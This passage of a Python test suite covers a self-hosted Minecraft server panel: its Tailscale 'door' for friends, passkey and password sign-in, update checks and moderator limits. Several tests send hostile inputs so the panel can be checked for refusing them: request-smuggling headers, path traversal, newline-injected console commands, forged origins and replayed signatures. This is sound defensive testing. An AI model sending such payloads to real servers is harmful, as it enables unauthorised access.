        self.assertEqual(config["tailnet_hosts"], ["homebase.tail1234.ts.net"])
        self.assertEqual(config["hosts"], ["panel.example.net"])  # the rest is left alone
        self.assertEqual(os.stat(f"{self.dir}/servers.json").st_mode & 0o777, 0o640)
        self.assertIn("https://homebase.tail1234.ts.net", done.stdout)
        done, calls, _ = self.run_it()  # again: signed in already
        self.assertNotIn("tailscale up", calls)
        done, calls, config = self.run_it("--off")
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        self.assertIn("tailscale serve --https=443 http://127.0.0.1:8090 off", calls)
        self.assertNotIn("tailnet_hosts", config)
        self.assertEqual(calls[-1], "systemctl restart classypanel")

    def test_a_name_that_isnt_tailscales_is_refused(self):
        with open(os.path.join(self.dir, "name"), "w") as f:
            f.write("evil.example.com")
        done, calls, config = self.run_it()
        self.assertEqual(done.returncode, 1)
        self.assertIn("MagicDNS", done.stdout)
        self.assertNotIn("tailnet_hosts", config)
        self.assertFalse(any("serve" in c for c in calls))
        self.assertEqual(self.run_it("--bogus")[0].returncode, 1)


class PanelUpdateTest(unittest.TestCase):
    """The settings page's "updates": what it shows, and that installing goes to classypanel-self-update.service."""
    more_env = {}

    def settings(self, config):
        pass

    def test_it_offers_only_a_newer_signed_release(self):
        self.sign_in()
        status, info = self.ask("/api/panel-update", {"do": "status"})
        self.assertEqual((status, info["current"], info["newest"], info["running"]), (200, panel.version(), None, False))
        self.assertEqual(self.ask("/api/panel-update", {"do": "install", "version": "9.0.0"})[0], 409)
        self.assertEqual(self.ask("/api/panel-update", {"do": "check"})[0], 502)  # the update checker isn't running here
        self.stop()
        self.put("release.json", json.dumps({"time": 1, "newest": "9.0.0"}))
        self.launch()
        self.sign_in()
        self.assertEqual(self.ask("/api/panel-update", {"do": "status"})[1]["newest"], "9.0.0")
        self.assertEqual(self.ask("/api/state")[1]["newer"], "9.0.0")  # so the menu of pcs can say so
        self.assertEqual(self.ask("/api/panel-update", {"do": "install", "version": "8.0.0"})[0], 409)  # only the one it found
        self.assertEqual(self.ask("/api/panel-update", {"do": "install", "version": "9.0.0"})[0], 200)
        with open(os.path.join(self.dir, "self-update.json")) as f:
            self.assertEqual(json.load(f), {"version": "9.0.0"})
        self.assertIn("--no-ask-password --no-block start classypanel-self-update.service", self.calls())
        self.stop()
        self.put("release.json", json.dumps({"time": 1, "newest": "0.0.1"}))
        self.launch()
        self.sign_in()
        self.assertIsNone(self.ask("/api/panel-update", {"do": "status"})[1]["newest"])  # older isn't offered


class FakePhone:
    """A phone with one passkey on it, the way a browser shows it to the page."""

    def __init__(self, kind="ec"):
        self.kind, self.ident, self.count = kind, os.urandom(32), 0
        self.key = {"ec": lambda: ec.generate_private_key(ec.SECP256R1()), "ed": ed25519.Ed25519PrivateKey.generate,
                    "rsa": lambda: rsa.generate_private_key(65537, 2048), "p384": lambda: ec.generate_private_key(ec.SECP384R1())}[kind]()

    def said(self, kind, challenge, origin, **more):
        return json.dumps({"type": kind, "challenge": challenge, "origin": origin, "crossOrigin": False, **more}).encode()

    def make(self, asked, origin, host=None, flags=0x45):
        host = hashlib.sha256((host or asked["host"]).encode()).digest()
        auth = host + struct.pack(">BI", flags, self.count) + bytes(16) + struct.pack(">H", len(self.ident)) + self.ident + b"\xa0"
        der = self.key.public_key().public_bytes(serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo)
        return {"client": passkey.text(self.said("webauthn.create", asked["challenge"], origin)), "auth": passkey.text(auth), "key": passkey.text(der)}

    def sign(self, asked, origin, host=None, flags=0x05, **more):
        auth = hashlib.sha256((host or asked["host"]).encode()).digest() + struct.pack(">BI", flags, self.count)
        client = self.said("webauthn.get", asked["challenge"], origin, **more)
        what = auth + hashlib.sha256(client).digest()
        signature = self.key.sign(what, ec.ECDSA(hashes.SHA256())) if self.kind == "ec" else self.key.sign(what) if self.kind == "ed" else \
            self.key.sign(what, padding.PKCS1v15(), hashes.SHA256())
        return {"id": passkey.text(self.ident), "client": passkey.text(client), "auth": passkey.text(auth), "signature": passkey.text(signature)}


class DoorTest(unittest.TestCase):
    """The friends' door: the real door.py in front of the real panel, and what strangers might try there."""
    more_env = {}
    NAME = "homebase.tail1234.ts.net"
    HOST, ORIGIN = NAME + ":8443", f"https://{NAME}:8443"

    def settings(self, config):
        config["tailnet_hosts"] = [self.NAME]

    def setUp(self):
        PanelTest.setUp(self)
        self.open_door()
        self.door_port = free_port()
        self.door = subprocess.Popen([sys.executable, "-I", os.path.join(ROOT, "app", "door.py")], stdout=subprocess.PIPE, text=True,
                                     env={"DOOR_PORT": str(self.door_port), "DOOR_PANEL": os.path.join(self.dir, "door.sock")})
        self.addCleanup(self.door.communicate)
        self.addCleanup(self.door.terminate)
        self.assertTrue(self.door.stdout.readline(), "the door didn't start")
        self.sign_in()

    def open_door(self):
        self.put("door.json", json.dumps({"state": "open", "host": self.HOST}))

    def knock(self, path, body=None, cookie="", headers=None, method=None):
        """Asks through the door, like a friend's browser does."""
        conn = http.client.HTTPConnection("127.0.0.1", self.door_port, timeout=10)
        send = {"Host": self.HOST, "Cookie": cookie, **({"X-Classypanel": "1"} if body is not None else {}), **(headers or {})}
        conn.request(method or ("GET" if body is None else "POST"), path, None if body is None else json.dumps(body), send)
        r = conn.getresponse()
        data = r.read()
        conn.close()
        self.headers = r.headers
        return r.status, json.loads(data) if r.headers["Content-Type"] == "application/json" else data

    def raw(self, data):
        with socket.create_connection(("127.0.0.1", self.door_port), timeout=10) as conn:
            conn.sendall(data)
            out = b""
            while chunk := conn.recv(65536):
                out += chunk
        return out

    def got(self):
        return "; ".join(c.split(";")[0] for c in self.headers.get_all("Set-Cookie") or [])

    def link(self, name="sam", role="moderator"):
        status, answer = self.ask("/api/helpers", {"do": "add", "name": name, "role": role})
        self.assertEqual(status, 200, answer)
        self.assertEqual(answer["link"], f"{self.ORIGIN}/#join={answer['code']}")
        return answer["code"], answer["id"]

    def join_with(self, phone, code):
        status, asked = self.knock("/api/passkey", {"do": "join", "code": code})
        self.assertEqual(status, 200, asked)
        return self.knock("/api/passkey", {"do": "joined", "code": code, **phone.make(asked, self.ORIGIN)})

    def sign_with(self, phone, **more):
        _, asked = self.knock("/api/passkey", {"do": "start"})
        return self.knock("/api/passkey", {"do": "finish", **phone.sign(asked, self.ORIGIN, **more)})

    def test_a_link_and_a_passkey(self):
        for number, kind in enumerate(("ec", "ed", "rsa")):
            code, ident = self.link(f"sam{number}")
            self.assertEqual(self.knock("/api/invite", {"code": code}), (200, {"name": f"sam{number}", "role": "moderator", "host": "homebase", "letters": 8, "named": False}))
            self.assertEqual(self.knock("/api/invite", {"code": code})[0], 200)  # looking doesn't use it up
            phone = FakePhone(kind)
            status, answer = self.join_with(phone, code)
            self.assertEqual(status, 200, answer)
            self.assertIn("classypanel-friend=", self.got())
            for cookie in self.headers.get_all("Set-Cookie"):
                self.assertIn("HttpOnly; SameSite=Strict; Secure", cookie)
            state = self.knock("/api/state?server=minecraft", cookie=self.got())[1]
            self.assertEqual(state["me"], {"id": ident, "name": f"sam{number}", "role": "moderator", "console": False})
            self.assertTrue(state["door"])
            self.assertEqual(self.knock("/api/invite", {"code": code})[0], 403)  # once only
            self.assertEqual(self.sign_with(phone)[0], 200)
            self.assertEqual(self.knock("/api/state", cookie=self.got())[0], 200)
        listed = {h["name"]: h for h in self.ask("/api/helpers", {"do": "list"})[1]["helpers"]}
        self.assertEqual(listed["sam0"]["how"], "a passkey")
        self.assertNotIn("passkeys", listed["sam0"])

    def test_a_passkey_with_another_name(self):
        code, ident = self.link("sam")
        self.assertEqual(self.knock("/api/passkey", {"do": "join", "code": code, "name": "owner"})[0], 409)
        phone, asked = FakePhone(), self.knock("/api/passkey", {"do": "join", "code": code, "name": "Sammy"})[1]
        self.assertEqual(asked["name"], "Sammy")
        self.assertEqual(self.knock("/api/passkey", {"do": "joined", "code": code, "name": "Sammy", **phone.make(asked, self.ORIGIN)})[0], 200)
        self.assertEqual(self.knock("/api/state", cookie=self.got())[1]["me"]["name"], "Sammy")
        self.assertEqual([h["name"] for h in self.ask("/api/helpers", {"do": "list"})[1]["helpers"]], ["Sammy"])

    def test_a_friend_inside_their_own_app(self):
        """A friend's phone app shows this panel through the door, with a sign-in that only works in that app."""
        app, code = "https://maple.tail1234.ts.net", self.link("maple")[0]
        inside = {"X-Classypanel-App": app}
        self.assertEqual(self.knock("/?app=" + quote(app))[0], 200)
        self.assertTrue(self.headers["Content-Security-Policy"].endswith("frame-ancestors " + app))
        self.assertEqual(self.knock("/here.html?app=" + quote(app))[0], 200)
        phone = FakePhone()
        asked = self.knock("/api/passkey", {"do": "join", "code": code}, headers=inside)[1]
        made = phone.make(asked, self.ORIGIN)
        self.assertEqual(self.knock("/api/passkey", {"do": "joined", "code": code, **made}, headers=inside)[0], 200)
        cookies = self.headers.get_all("Set-Cookie")
        self.assertEqual([c.split("=")[0] for c in cookies], ["classypanel-friend-app", "classypanel-friend-device-app"])
        self.assertTrue(all(c.endswith("; Secure; SameSite=None; Partitioned") for c in cookies))
        self.assertEqual(self.knock("/api/state", cookie=self.got(), headers=inside)[1]["me"]["name"], "maple")
        self.assertEqual(self.knock("/api/state", cookie=self.got())[0], 401)
        def sign(headers, **more):
            asked = self.knock("/api/passkey", {"do": "start"}, headers=headers)[1]
            return self.knock("/api/passkey", {"do": "finish", **phone.sign(asked, self.ORIGIN, **more)}, headers=headers)[0]
        self.assertEqual(sign(inside, crossOrigin=True, topOrigin=app), 200)
        self.assertEqual(sign(inside, crossOrigin=True), 200)  # not every browser says which page is around it
        self.assertEqual(sign(inside, crossOrigin=True, topOrigin="https://evil.example"), 403)
        self.assertEqual(sign({}, crossOrigin=True, topOrigin=app), 403)
        self.assertEqual(sign({}, topOrigin=app), 403)

    def test_a_passkey_only_works_the_way_it_should(self):
        code, ident = self.link()
        phone, asked = FakePhone(), self.knock("/api/passkey", {"do": "join", "code": code})[1]
        make = lambda **more: self.knock("/api/passkey", {"do": "joined", "code": code, **phone.make(asked, **{"origin": self.ORIGIN, **more})})[0]
        self.assertEqual(make(origin="https://homebase.tail1234.ts.net.evil.example"), 403)
        self.assertEqual(make(host="evil.example"), 403)
        self.assertEqual(make(flags=0x41), 403)  # the phone didn't check who it was
        self.assertEqual(self.join_with(FakePhone("p384"), code)[0], 403)
        started = self.knock("/api/passkey", {"do": "start"})[1]
        self.assertEqual(self.knock("/api/passkey", {"do": "joined", "code": code, **phone.make(started, self.ORIGIN)})[0], 403)  # a challenge for something else
        other, _ = self.link("riley", "viewer")
        self.assertEqual(self.knock("/api/passkey", {"do": "joined", "code": other, **phone.make(asked, self.ORIGIN)})[0], 403)  # or for another link
        self.assertEqual(make(), 200)
        self.assertEqual(self.join_with(phone, other)[0], 403)  # a passkey belongs to one person

        self.assertEqual(self.sign_with(phone, flags=0x01)[0], 403)
        self.assertEqual(self.sign_with(phone, host="evil.example")[0], 403)
        self.assertEqual(self.sign_with(phone, crossOrigin=True)[0], 403)
        self.assertEqual(self.sign_with(FakePhone())[0], 403)  # nobody's
        thief = FakePhone()
        thief.ident = phone.ident
        self.assertEqual(self.sign_with(thief)[0], 403)
        started = self.knock("/api/passkey", {"do": "start"})[1]
        answer = {"do": "finish", **phone.sign(started, self.ORIGIN)}
        self.assertEqual(self.knock("/api/passkey", answer)[0], 200)
        self.assertEqual(self.knock("/api/passkey", answer)[0], 403)  # somebody heard it and says it again
        phone.count = 7
        self.assertEqual(self.sign_with(phone)[0], 200)
        phone.count = 6
        self.assertIn("copied", self.sign_with(phone)[1]["error"])
        for bad in ({}, {"id": 5}, {"client": None}, {"client": "%%%"}, {"client": "e30"}, {"auth": "AAAA"}, {"signature": "x" * 5000}):
            self.assertEqual(self.knock("/api/passkey", {"do": "finish", "id": passkey.text(phone.ident), **bad})[0], 403, bad)
        self.ask("/api/helpers", {"do": "remove", "id": ident})
        phone.count = 9
        self.assertEqual(self.sign_with(phone)[0], 403)

    def test_the_password_way(self):
        code, _ = self.link("riley", "viewer")
        join = lambda code, password, **more: self.knock("/api/join", {"code": code, "password": password, **more})
        self.assertIn("at least 15", join(code, "fourteen chars")[1]["error"])
        for easy in ("passwordpassword1", "123456789012345678", "rileyrileyrileyriley", "homebaseminecraft12", "aaaaaaaaaaaaaaaaaa"):
            self.assertIn("too easy", join(code, easy)[1]["error"], easy)
        self.assertEqual(join(code, "velvet otter ladder nine")[0], 200)
        self.assertEqual(self.knock("/api/state", cookie=self.got())[1]["me"]["role"], "viewer")
        self.assertEqual(self.knock("/api/login", {"name": "Riley", "password": "velvet otter ladder nine"})[0], 200)

        code, ident = self.link("sam")
        status, answer = join(code, "vq7 otter")
        self.assertEqual(status, 409)
        secret = answer["two_step"]["secret"].replace(" ", "")
        self.assertEqual(join(code, "vq7 otter", app_code="000000" if panel.totp(secret, int(time.time() // 30)) != "000000" else "111111")[0], 403)
        self.assertEqual(join(code, "vq7 otter")[1]["two_step"]["secret"].replace(" ", ""), secret)  # still the one in their app
        self.assertEqual(join(code, "vq7 otter", app_code=panel.totp(secret, int(time.time() // 30)))[0], 200)
        cookie = self.got()
        self.assertEqual(self.knock("/api/state", cookie=cookie)[1]["me"]["name"], "sam")
        self.assertTrue(self.knock("/api/login", {"name": "sam", "password": "vq7 otter"})[1]["code_needed"])
        self.assertEqual(self.knock("/api/two-step", {"do": "off", "code": panel.totp(secret, int(time.time() // 30) + 1)}, cookie)[0], 409)  # they need it here

    def test_a_helper_from_before_needs_a_better_sign_in_here(self):
        code, ident = self.link("bea", "viewer")
        self.ask("/api/join", {"code": code, "password": "ten letter"}, {"Cookie": ""})
        home = self.headers.get_all("Set-Cookie")[0].split(";")[0]
        self.assertEqual(self.ask("/api/state", headers={"Cookie": home})[0], 200)
        self.assertEqual(self.knock("/api/state", cookie=home.replace("classypanel=", "classypanel-friend="))[0], 401)
        self.assertIn("new invite link", self.knock("/api/login", {"name": "bea", "password": "ten letter"})[1]["error"])
        # a viewer with only a long password who becomes a moderator needs a second step too
        code, ident = self.link("riley", "viewer")
        self.knock("/api/join", {"code": code, "password": "velvet otter ladder nine"})
        cookie = self.got()
        self.assertEqual(self.knock("/api/state", cookie=cookie)[0], 200)
        self.ask("/api/helpers", {"do": "role", "id": ident, "role": "moderator"})
        self.assertEqual(self.knock("/api/state", cookie=cookie)[0], 401)

    def test_the_owner_has_no_way_in_here(self):
        self.assertEqual(self.knock("/api/login", {"password": "correct horse"})[0], 403)
        self.assertEqual(self.knock("/api/login", {"name": "owner", "password": "correct horse"})[0], 403)
        token = self.cookie.split("=", 1)[1]
        self.assertEqual(self.ask("/api/state")[0], 200)
        for cookie in (self.cookie, "classypanel-friend=" + token):  # a session of the owner's is nobody here
            self.assertEqual(self.knock("/api/state", cookie=cookie)[0], 401)
        for path in ("/api/pair", "/api/setup", "/api/helpers", "/api/door", "/api/notifications", "/api/panel-update", "/api/pairing", 
                     "/api/minecraft/backup", "/api/minecraft/restore", "/api/minecraft/delete", "/api/minecraft/apply", "/api/minecraft/rule", "/api/minecraft/lock",
                     "/api/minecraft/times", "/api/minecraft/copies", "/api/minecraft/upload", "/api/minecraft/updates", "/api/minecraft/build", "/api//state", "/API/state",
                     "/api/minecraft/%73top", "/../api/helpers", "/api/minecraft/start/../stop"):
            self.assertEqual(self.knock(path, {}, cookie=self.cookie)[0], 404, path)
        self.assertEqual(self.knock("/api/minecraft/stop", {}, cookie=self.cookie)[0], 401)  # there for helpers, but the owner isn't signed in here
        self.assertEqual(self.knock("/api/minecraft/copies/windows")[0], 404)
        self.assertEqual(self.knock("/api/setup"), (200, {"open": False, "door": True}))
        self.assertEqual(self.ask("/api/passkey", {"do": "join", "code": "x"}, {"Cookie": ""})[0], 401)  # and none of this at home

    def test_the_panel_refuses_it_by_itself_too(self):
        """If someone took over door.py, they could send the panel anything over its socket. That has to get them nothing more."""
        def straight(path, body=None, cookie="", host=self.HOST):
            with socket.socket(socket.AF_UNIX) as conn:
                conn.connect(os.path.join(self.dir, "door.sock"))
                data = json.dumps(body).encode() if body is not None else b""
                conn.sendall(f"{'GET' if body is None else 'POST'} {path} HTTP/1.1\r\nHost: {host}\r\nCookie: {cookie}\r\nX-Classypanel: 1\r\nContent-Length: {len(data)}\r\nConnection: close\r\n\r\n".encode() + data)
                out = b""
                while chunk := conn.recv(65536):
                    out += chunk
            return int(out.split(b" ", 2)[1])
        token = self.cookie.split("=", 1)[1]
        for cookie in (self.cookie, "classypanel-friend=" + token):
            self.assertEqual(straight("/api/state", cookie=cookie), 401)
            self.assertEqual(straight("/api/helpers", {"do": "list"}, cookie), 404)
            self.assertEqual(straight("/api/minecraft/files", {"op": "read", "path": "server.properties"}, cookie), 401)
        self.assertEqual(straight("/api/setup", {"code": "x", "password": "a long password"}), 404)
        self.assertEqual(straight("/api/state", host=f"127.0.0.1:{self.port}"), 421)
        self.assertEqual(straight("/api/login", {"password": "correct horse"}), 403)
        import door
        for path in [*panel.FILES, "/api/setup", "/api/about", "/api/state", "/api/alerts", "/api/minecraft/events", "/api/minecraft/history", "/api/minecraft/skin"]:
            self.assertTrue(door.GETS.fullmatch(path), path)
        self.assertEqual(door.POSTS.pattern.replace("{1,30}", "+"), panel.DOOR_POSTS.pattern)
        self.assertTrue(door.GETS.pattern.endswith(panel.DOOR_GETS.pattern.replace("+", "{1,30}")))

    def test_odd_requests_are_refused(self):
        good = f"GET /api/setup HTTP/1.1\r\nHost: {self.HOST}\r\n"
        self.assertIn(b" 200 ", self.raw(f"{good}\r\n".encode()).split(b"\r\n")[0])
        post = f"POST /api/invite HTTP/1.1\r\nHost: {self.HOST}\r\nX-Classypanel: 1\r\n"
        for bad in (f"{post}Transfer-Encoding: chunked\r\n\r\n0\r\n\r\n", f"{post}Content-Length: 2\r\nContent-Length: 40\r\n\r\n{{}}", f"{post}Content-Length: +2\r\n\r\n{{}}",
                    f"{post}Content-Length: 2, 2\r\n\r\n{{}}", f"{post}Content-Length: 2\r\n\r\n{{}}GET /api/state HTTP/1.1\r\n\r\n", f"{good}Host: elsewhere\r\n\r\n",
                    f"{good}Content-Length: 5\r\n\r\nhello", f"{good}X-Odd: a\nCookie: b\r\n\r\n", f"{good} folded: x\r\n\r\n", f"{good}Bad Name: x\r\n\r\n", f"{good}Cookie : x\r\n\r\n",
                    "GET /api/setup HTTP/1.1\r\n\r\n", f"GET http://{self.HOST}/ HTTP/1.1\r\n\r\n", f"CONNECT x:1 HTTP/1.1\r\nHost: {self.HOST}\r\n\r\n", "\r\n\r\n",
                    f"GET /api/setup HTTP/2.0\r\nHost: {self.HOST}\r\n\r\n", f"GET /api/setup  HTTP/1.1\r\nHost: {self.HOST}\r\n\r\n", f"PUT /api/setup HTTP/1.1\r\nHost: {self.HOST}\r\n\r\n"):
            self.assertIn(b" 400 ", self.raw(bad.encode()).split(b"\r\n")[0], bad)
        self.assertIn(b" 413 ", self.raw(f"{post}Content-Length: 9000\r\n\r\n".encode()).split(b"\r\n")[0])
        self.assertIn(b" 413 ", self.raw(good.encode() + b"X-Long: " + b"a" * 20000).split(b"\r\n")[0])
        began = time.monotonic()  # one byte at a time
        with socket.create_connection(("127.0.0.1", self.door_port), timeout=30) as conn, self.assertRaises(OSError):
            conn.sendall(f"{post}Content-Length: 8000\r\n\r\n".encode())
            while time.monotonic() - began < 20:
                conn.sendall(b"x")
                time.sleep(0.2)
        self.assertLess(time.monotonic() - began, 13)
        self.assertEqual(self.knock("/", headers={"Host": "evil.example"})[0], 421)
        self.assertEqual(self.knock("/", headers={"Host": f"127.0.0.1:{self.port}"})[0], 421)
        self.assertEqual(self.knock("/api/invite", {"code": "x"}, headers={"X-Classypanel": "0"})[0], 403)
        status, page = self.knock("/")
        self.assertEqual((status, self.headers["X-Robots-Tag"]), (200, "noindex"))
        self.assertIn(b'id="boot"', page)

    def test_strangers_cant_keep_people_out(self):
        code, _ = self.link("riley", "viewer")
        self.knock("/api/join", {"code": code, "password": "velvet otter ladder nine"})
        known = self.got()
        tries = [self.knock("/api/login", {"name": "riley", "password": "nope"})[0] for _ in range(7)]
        self.assertEqual(tries, [403] * 5 + [429] * 2)
        self.assertEqual(self.knock("/api/login", {"name": "riley", "password": "velvet otter ladder nine"}, known)[0], 200)  # on the phone they use
        self.assertEqual(self.ask("/api/login", {"password": "correct horse"}, {"Cookie": ""})[0], 200)  # and the owner at home, on a new device
        for _ in range(12):
            self.assertEqual(self.knock("/api/invite", {"code": "ABCD-EFGH-JKMN"})[0], 403)
            self.knock("/api/passkey", {"do": "start"})
        code, _ = self.link("sam")
        self.assertEqual(self.join_with(FakePhone(), code)[0], 200)
        self.process.terminate()
        said = self.process.communicate()[1]
        self.assertEqual(said.count("wrong password"), 1)  # they can't fill the logs either
        self.assertEqual(said.count("invite link that doesn't work"), 1)
        self.launch()

    def test_strange_input_doesnt_reach_the_logs(self):
        code, _ = self.link("sam")
        secret = self.knock("/api/join", {"code": code, "password": "vq7 otter"})[1]["two_step"]["secret"].replace(" ", "")
        self.knock("/api/join", {"code": code, "password": "vq7 otter", "app_code": panel.totp(secret, int(time.time() // 30))})
        self.assertEqual(self.knock("/api/login", {"name": "sam", "password": "\ud800"})[0], 400)  # half a character
        self.assertEqual(self.knock("/api/login", {"name": "sam", "password": "vq7 otter", "code": "\uff11\uff12\uff13\uff14\uff15\uff16"})[0], 403)  # digits, but not ours
        self.assertEqual(self.knock("/api/alerts")[0], 401)
        self.process.terminate()
        said = self.process.communicate()[1]
        self.assertNotIn("error", said)
        self.launch()

    def test_errors_at_the_door_are_logged_once(self):
        handler = panel.DoorHandler.__new__(panel.DoorHandler)
        handler.panel, handler.path, handler.headers, said = unittest.mock.Mock(), "/", {"Host": self.HOST}, []
        handler.panel.door_host.return_value, handler.panel.murmured = self.HOST, {}
        handler.panel.murmur = lambda *args: panel.Panel.murmur(handler.panel, *args)
        handler.sorry = lambda status, *_: said.append(status)

        def broken():
            raise TypeError("odd")
        with unittest.mock.patch("sys.stderr", io.StringIO()) as log:
            for _ in range(50):
                handler.guarded(broken)
        self.assertEqual((said, log.getvalue().count("\n")), ([500] * 50, 1))
        self.assertIn("TypeError", log.getvalue())

    def test_what_a_moderator_can_do_here(self):
        code, ident = self.link("sam")
        self.join_with(FakePhone(), code)
        sam = self.got()
        do = lambda action, body: self.knock(f"/api/minecraft/{action}", body, sam)[0]
        self.assertEqual(do("command", {"command": "list"}), 200)
        self.assertEqual(do("player", {"do": "kick", "name": "MossyMo"}), 200)
        for typed in ("op sam", "/op sam", "say hi\nop sam", "list\nop sam", "sayop", "execute run say hi", ""):
            self.assertEqual(do("command", {"command": typed}), 403, typed)
        for what in ("op", "deop", "forget"):
            self.assertEqual(do("player", {"do": what, "name": "sam", "id": "a" * 32}), 403, what)
        self.assertEqual(do("player", {"do": {}, "name": "sam"}), 404)
        self.assertEqual(do("stop", {}), 403)
        self.assertNotEqual(do("command", {"command": "say hello"}), 403)
        self.assertEqual(do("files", {"op": "read", "path": "server.properties"}), 403)
        self.ask("/api/helpers", {"do": "console", "id": ident, "on": True})
        self.assertEqual(do("command", {"command": "op sam"}), 200)
        self.assertNotEqual(do("stop", {}), 403)
        for typed in ("stop", "minecraft:stop", "execute run stop", "/execute as @a run minecraft:stop"):
            self.assertEqual(do("command", {"command": typed}), 409, typed)
        self.ask("/api/helpers", {"do": "role", "id": ident, "role": "viewer"})
        self.assertEqual(do("command", {"command": "list"}), 403)
        self.ask("/api/helpers", {"do": "role", "id": ident, "role": "moderator"})
        self.assertEqual(do("command", {"command": "op sam"}), 403)  # it doesn't come back by itself
        self.assertEqual(self.ask("/api/helpers", {"do": "console", "id": ident, "on": "yes"})[0], 400)

    def test_helpers_dont_see_where_players_live(self):
        line = {"__CURSOR": "s=1;i=1", "__REALTIME_TIMESTAMP": "1797616895093177"}
        self.put("journal", json.dumps({**line, "MESSAGE": "[09:32:17] [Server thread/INFO]: MossyMo[/203.0.113.9:50112] logged in with entity id 5 at ([world]1.5, 64.0, 2.5)"}))
        code, _ = self.link("riley", "viewer")
        self.join_with(FakePhone(), code)
        riley = self.got()
        self.assertEqual(self.knock("/api/state", cookie=riley)[1]["log"]["lines"][0]["text"], "MossyMo[/(hidden):50112] logged in with entity id 5 at ([world]1.5, 64.0, 2.5)")
        self.assertIn("203.0.113.9", self.ask("/api/state")[1]["log"]["lines"][0]["text"])  # the owner does
        self.put("chat", json.dumps({**line, "MESSAGE": "[09:32:17] [Server thread/INFO]: MossyMo[/203.0.113.9:50112] logged in"}))
        search = lambda words: [e["text"] for e in self.knock("/api/minecraft/search?q=" + words, cookie=riley)[1]["lines"]]  # noqa: E731
        self.assertEqual((search("203.0"), search("mossymo")), ([], ["MossyMo[/(hidden):50112] logged in"]))
        for text, shown in (("[/[2001:db8::1]:5000] left", "[/[(hidden)]:5000] left"), ("/2001:db8:0:0:0:0:0:1:25565 x", "/(hidden):25565 x"), ("ban-ip 198.51.100.7", "ban-ip (hidden)"),
                            ("12:00:01 std::a 1.21.4 at 127.0.0.1:25575", None), ("from 1.2.3.4.", "from (hidden)."), ("::ffff:198.51.100.7", None), ("x -1:64:-3", None)):
            got = panel.hide_addresses(text)
            if "198.51" in text:
                self.assertNotIn("198.51", got)
            else:
                self.assertEqual(got, shown or text)

    def test_it_closes_right_away_and_by_itself(self):
        code, _ = self.link("riley", "viewer")
        phone = FakePhone()
        self.join_with(phone, code)
        riley = self.got()
        os.remove(os.path.join(self.dir, "door.json"))
        self.assertEqual(self.knock("/", cookie=riley)[0], 503)
        self.assertEqual(self.knock("/api/state", cookie=riley)[0], 503)
        self.assertIsNone(self.ask("/api/helpers", {"do": "add", "name": "sam", "role": "viewer"})[1]["link"])
        self.open_door()
        self.assertEqual(self.knock("/api/state", cookie=riley)[0], 200)
        for state in ({"state": "open", "host": "evil.example:8443"}, {"state": "waiting", "host": self.HOST}, ["open"]):
            self.put("door.json", json.dumps(state))
            self.assertEqual(self.knock("/")[0], 503, state)
        self.open_door()
        self.stop()
        self.assertEqual(self.knock("/")[0], 503)  # the panel is off
        self.put("release.json", json.dumps({"time": time.time() * 1000, "newest": "99.0.0", "security": "99.0.0"}))
        self.launch()
        self.assertEqual(self.knock("/")[0], 503)
        answer = self.ask("/api/door", {"do": "status"})[1]
        self.assertEqual((answer["state"], answer["unsafe"], answer["host"]), ("shut", "99.0.0", None))
        self.assertIn("update classypanel to 99.0.0", self.ask("/api/door", {"do": "on"})[1]["error"])

    def answered(self):
        """What the panel asked door.sh to do, or None."""
        try:
            with open(os.path.join(self.dir, "door-answer.json")) as f:
                return json.load(f)["do"]
        except FileNotFoundError:
            return None

    def test_it_closes_once_nobody_has_access(self):
        ids = [self.link(name, "viewer")[1] for name in ("riley", "sam")]
        self.ask("/api/helpers", {"do": "remove", "id": ids[0]})
        self.assertIsNone(self.answered())  # sam's invite still waits
        self.ask("/api/helpers", {"do": "remove", "id": ids[1]})
        self.assertEqual(self.answered(), "off")

    def test_it_only_opens_for_someone(self):
        os.remove(os.path.join(self.dir, "door.json"))
        self.assertIn("invite someone first", self.ask("/api/door", {"do": "on"})[1]["error"])
        self.ask("/api/helpers", {"do": "add", "name": "riley", "role": "viewer"})
        self.assertIsNone(self.answered())  # an invite alone opens nothing
        self.assertEqual(self.ask("/api/door", {"do": "on"})[0], 200)
        self.assertEqual(self.answered(), "on")

    def test_an_invite_that_ran_out_keeps_nothing_open(self):
        self.stop()
        self.put("helpers.json", json.dumps({"aa": {"name": "late", "role": "viewer", "invite": "x", "invite_until": time.time() - 5}}))
        with open(os.path.join(self.dir, "config")) as f:
            self.put("config", json.dumps({**json.load(f), "watch_seconds": 0.05}))
        self.launch()
        for _ in range(100):
            if self.answered():
                break
            time.sleep(0.05)
        self.assertEqual(self.answered(), "off")

    def test_the_switch(self):
        self.assertEqual(self.ask("/api/door", {"do": "status"})[1]["state"], "open")
        self.assertEqual(self.ask("/api/door", {"do": "off"})[0], 200)
        self.assertIn("--no-ask-password --no-block start classypanel-door-switch.service", self.calls())
        with open(os.path.join(self.dir, "door-answer.json")) as f:
            self.assertEqual(json.load(f), {"do": "off"})
        self.put("backup", "activating")  # what the fake systemctl says about other units
        link = "https://login.tailscale.com/f/funnel?node=nABC123"
        self.put("door.json", json.dumps({"state": "waiting", "link": link}))
        answer = self.ask("/api/door", {"do": "status"})[1]
        self.assertEqual((answer["state"], answer["link"]), ("waiting", link))
        self.assertEqual(self.ask("/api/door", {"do": "on"})[0], 409)  # one at a time
        self.put("door.json", json.dumps({"state": "waiting", "link": "https://evil.example/"}))
        self.assertIsNone(self.ask("/api/door", {"do": "status"})[1]["link"])
        self.put("backup", "inactive")
        self.put("door.json", json.dumps({"state": "failed", "error": "no luck"}))
        self.assertEqual(self.ask("/api/door", {"do": "status"})[1]["error"], "no luck")
        code, _ = self.link_without_door()
        cookie = self.join_home(code)
        self.assertEqual(self.ask("/api/door", {"do": "on"}, {"Cookie": cookie})[0], 403)  # only the owner's

    def link_without_door(self):
        answer = self.ask("/api/helpers", {"do": "add", "name": "bea", "role": "moderator"})[1]
        self.assertIsNone(answer["link"])
        return answer["code"], answer["id"]

    def join_home(self, code):
        self.assertEqual(self.ask("/api/join", {"code": code, "password": "a long password"}, {"Cookie": ""})[0], 200)
        return self.headers.get_all("Set-Cookie")[0].split(";")[0]

    def test_moderators_from_before_keep_their_console(self):
        self.stop()
        self.put("helpers.json", json.dumps({"aa": {"name": "old", "role": "moderator"}, "bb": {"name": "watcher", "role": "viewer"}}))
        self.launch()
        self.assertEqual({h["name"]: h["console"] for h in self.ask("/api/helpers", {"do": "list"})[1]["helpers"]}, {"old": True, "watcher": False})


class OwnerPasskeyTest(DoorTest):
    """The owner's own passkeys: made while signed in, with the password, each for one address, and never for the friends' door."""
